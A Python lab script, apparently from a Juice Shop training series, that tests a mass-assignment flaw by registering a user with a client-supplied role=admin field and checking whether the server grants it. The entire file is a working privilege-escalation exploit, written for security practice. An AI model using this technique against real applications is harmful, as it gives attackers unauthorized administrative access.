#!/usr/bin/env python3
"""
juice_challenge_05_register_admin.py — mass-assignment: register with role=admin.

Juice Shop's POST /api/Users accepts a `role` field client-side. A legitimate
registration (the baseline) omits role; the attack adds role=admin (and
deluxe) to see whether the server honours the client-supplied privilege.
Run: python3 juice_challenge_05_register_admin.py [--config path/to/juice_config.yaml]
"""
import argparse
import os
import sys

import requests

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import juice_common as jc


def find_config():
    if os.path.exists("juice_config.yaml"):
        return "juice_config.yaml"
    return os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "juice_config.yaml")


def main():
    ap = argparse.ArgumentParser(description="Register with role=admin (mass assignment)")
    ap.add_argument("--config", default=find_config())
    args = ap.parse_args()

    cfg = jc.load_config(args.config)
    base = jc.base_url(cfg)
    tout = jc.timeout(cfg)
    email = jc.rand_email("regadmin")
    pw = jc.rand_password()
    hdrs = jc.consumer_headers(805)
    hdrs["Content-Type"] = "application/json"

    # baseline: a normal registration (no role field)
    base_payload = {"email": jc.rand_email("normalreg"), "password": pw,
                    "passwordRepeat": pw, "securityQuestion": {"id": 1}, "securityAnswer": "lab"}
    r = requests.post(f"{base}/api/Users", json=base_payload, headers=hdrs, timeout=tout)
    print(f"baseline  register (no role) -> HTTP {r.status_code}")

    # attack: same registration but with a client-supplied role
    attack_payload = dict(base_payload)
    attack_payload.update({"email": email, "role": "admin", "username": "lab-admin"})
    r = requests.post(f"{base}/api/Users", json=attack_payload, headers=hdrs, timeout=tout)
    print(f"attack    register role=admin  -> HTTP {r.status_code} body={r.text[:160]}")

    # check the role the server actually assigned by logging in as the new user
    token = jc.login(base, email, pw, hdrs, tout)
    if token:
        role = jc.token_role(token)
        print(f"whoami    new user role        -> {role!r}  {'[ESCALATED]' if role == 'admin' else ''}")
    else:
        print("whoami    could not log in as the new user")

    print("\nDone — mass-assignment / privilege-escalation pattern exercised.")


if __name__ == "__main__":
    main()
